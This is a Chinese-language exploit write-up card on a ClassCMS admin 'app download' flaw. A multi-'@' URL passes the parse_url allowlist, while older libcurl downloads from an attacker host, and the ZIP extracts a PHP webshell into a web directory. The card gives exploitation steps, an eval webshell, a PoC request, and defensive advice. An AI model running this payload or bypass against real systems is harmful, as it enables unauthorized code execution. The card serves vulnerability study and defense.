---
id: web-generic-file-upload-classcms-downloadclass-url-allowlist-zip-webshell
title: ClassCMS 后台应用下载任意远程拉取：parse_url/libcurl 多 @ 绕过域名白名单 + ZIP 解压落 WebShell
type: scenario
domain: web
path: web/generic/file-upload
technique: classcms-downloadclass-url-allowlist-zip-webshell
aliases:
- ClassCMS 下载应用 getshell
- downloadClass 任意文件下载
- parse_url curl 多 @ 域名白名单绕过
- classhash ZIP 解压目录
- 后台应用商店 RCE
tags:
- web
- php
- file-upload
- zip
- cms
- classcms
- ssrf
- parse-url
- libcurl
- parser-differential
- webshell
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V851
  verified_at: '2026-11-16T08:10:26+08:00'
  notes: 已对照原文与13张图片核对：downloadClass→download 的 parse_url host 白名单（classcms.com;classcms.uuu.la）、curl 写 cache/shop 临时文件、unzip 解压到 class/{classhash}、'安装包格式错误'回显侧信道、蚁剑连接 lyy.php 均一致；已用 PHP 7.3 实测修正 parse_url 的 user/pass 拆分（原卡 user/pass 写反），并保留文章 u:p 变体说明。dedup=new，与 parse_url/libcurl SSRF 卡及各类 ZIP 安装卡非同链；原文未给出明确的受影响版本区间（标题『某CMS2.4』视为目标环境），未 set-versions
---

## 一句话结论

ClassCMS 后台「应用管理 → 应用下载」接口把用户可控的 `url` 交给 libcurl 下载，并用 `parse_url()` 的 host 做域名白名单校验；构造 `http://@<attacker>:80@classcms.com/shell.zip` 这类多 `@` URL 时，`parse_url` 取最后一个 `@` 后的 `classcms.com` 通过校验，而旧版 libcurl 按第一个 `@` 实际连接攻击者服务器，从而把含 PHP 木马的 ZIP 下载到 `cache/shop/`，再由 `unzip()` 解压到 Web 可访问的 `/class/{classhash}/`，访问解压出的 PHP 文件即获得 WebShell。需要后台管理员权限。

## 原理

- **入口**：后台应用下载功能对应 `admin?do=shop:downloadClass&ajax=1`，参数 `url` 为下载地址、`classhash` 为解压目录名；`/class/shop/shop.php` 的 `downloadClass()` 调用 `download($url, $classfile)`，失败时返回「下载失败」。
- **白名单校验**：`download()` 先合并允许的 host 列表（`defaultHost()` 返回 `classcms.com;classcms.uuu.la`，再并入 `config('host')`），然后：
  ```php
  $checkurl = parse_url($url);
  if (!isset($checkurl['host']) || !in_array($checkurl['host'], $hosts)) return false;
  ```
  校验通过后 `curl_setopt($curl, CURLOPT_URL, $url)` 并 `curl_exec` 把响应写入 `cache/shop/<随机名>.class`。
- **解析器分歧**：PHP `parse_url()` 按 RFC 3986 处理 authority，userinfo 取到**最后一个 `@`** 为止，因此 `http://@192.168.159.1:80@classcms.com/lyy.zip` 解析出 `user="@192.168.159.1"`、`pass="80"`、`host="classcms.com"`、`path="/lyy.zip"`（PHP 7.3 实测；文章截图用 `http://u:p@192.168.159.1:80@classcms.com/1.zip` 演示，得到 user=`u`、pass=`p@192.168.159.1:80`），host 命中白名单；旧版 libcurl 则按**第一个 `@`** 切分 userinfo，实际连接 `192.168.159.1:80`，残留的 `@classcms.com` 在 host:port 解析中被忽略。校验看到的主机与实际请求目标不一致，构成 URL parser differential（Orange Tsai 2017《A New Era of SSRF》所述问题）。
- **下载与解压**：`unzip($src_file, $dest_dir)` 在 `ZipArchive` 可用时执行 `$zip->extractTo($dest_dir)`，`$src_file` 是 curl 落盘的临时文件，`$dest_dir` 为 `class/{classhash}`。因此 `classhash` 直接决定解压目录名，ZIP 内的任意文件名都会被还原到该目录。
- **为什么解压后仍报错**：下载解压成功后，后续安装包结构校验不通过会返回「安装包格式错误，请重试」；该报错出现在解压后的分支，反而可作为「已下载并解压」的侧信道（此时临时文件被 `unlink`，但解压出的文件保留）。
- **版本边界**：较新的 libcurl（>= 7.54.0）对多个 `@` 会直接报错；文章在 phpStudy 的多版本 PHP 上测试，较新的 7.x 已无法复现，利用前需按目标的 curl 版本实测。文章未给出受影响的精确 PHP/curl 版本区间。

## 触发条件

- 攻击者持有 ClassCMS 后台管理员会话（该功能在后台应用下载处）。
- 目标 PHP 环境启用 curl 与 `ZipArchive`（php_zip 默认开启），且 libcurl 版本仍接受多 `@` URL。
- 攻击者服务器可被目标访问，且能托管 ZIP 文件。
- `class/` 目录可写并位于 Web 根下、PHP 文件可被解析；`classhash` 由攻击者控制。

## 利用步骤

1. 登录后台，打开「管理 → 应用管理 → 应用下载」，任选一个应用点击「下载」，先抓第一个请求（`do=shop:index&ajax=1&action=fileurl&from=install`，携带 `classhash`、`version`、`csrf`）。
2. 发送第二个请求到 `do=shop:downloadClass&ajax=1`，参数改为 `classhash=<目录名>&url=http://@<attacker-ip>:<port>@classcms.com/<shell>.zip&csrf=<原值>`。
3. 服务端白名单校验通过后，libcurl 实际从攻击者服务器下载 ZIP，保存到 `cache/shop/` 并解压到 `class/<目录名>/`。
4. 响应「安装包格式错误，请重试」说明已成功下载并解压。
5. 访问 `http://target/ClassCMS/class/<目录名>/<shell>.php`，用蚁剑等工具连接（示例密码参数为 `lyy`）。

## PoC

恶意 ZIP 内容：`lyy.php`

```php
<?php phpinfo();@eval($_POST['lyy']);?>
```

下载请求：

```http
POST /admin666?do=shop:downloadClass&ajax=1 HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
Cookie: token_xxx=...; csrf_xxx=...

classhash=test&url=http://@192.168.159.1:80@classcms.com/lyy.zip&csrf=1547308b
```

访问 `http://target/ClassCMS/class/test/lyy.php`，POST `lyy=phpinfo();` 执行代码，随后可用蚁剑连接。

## 变体与关联

- 同解析器分歧的 SSRF 版本（内网黑名单绕过、回显读取内网服务）：[web-generic-ssrf-php-parse-url-libcurl-multi-at-differential]；本卡利用同一分歧绕过正向域名白名单并落文件。
- 关联 ZIP 安装/解压类落地链：[web-generic-file-upload-cms-addon-info-php-zip-installer-rce]（上传 ZIP 安装模板/模块）、[web-generic-file-upload-import-extract-before-validate-cache-webshell]（先解压后校验）、[web-generic-file-upload-ipa-autounzip-jsp-webshell]。
- 变体：`classhash` 可改名以避开已有目录；若目标支持 `..` 或符号链接条目，可进一步测试解压路径穿越（文章未验证）。
- 变体：若白名单改用 suffix/prefix 字符串匹配，可尝试 `classcms.com@attacker`、子域名前缀等其它 userinfo 形态。
- 边界：要求管理员权限；新版 libcurl 拒绝多 `@`；`ZipArchive` 缺失时 `unzip` 走其他分支。

## 检测与防御

- 修复：校验与请求使用同一解析器与规范化 URL；禁止 URL 中出现 userinfo（`@`），解析后重建 URL 再请求；对下载目标做完整 URL（scheme/host/port/path）白名单而非仅比较 host 字符串。
- 加固：应用下载只允许官方预设的完整 URL 列表，不允许用户提交任意地址；下载的压缩包先解压到非 Web 目录并校验包结构/文件类型，禁止 PHP 执行；`class/` 目录禁止脚本解析。
- 检测：后台下载请求中 URL 含多个 `@`、内网 IP、非官方域名；`cache/shop/` 出现 ZIP/临时文件后 `class/` 下新增 PHP 文件；访问 `/class/<随机目录>/` 下 PHP 的请求。
- 响应：删除解压目录与缓存文件，修改管理员口令并排查同入口其它操作；升级 libcurl/PHP 至拒绝畸形 URL 的版本。
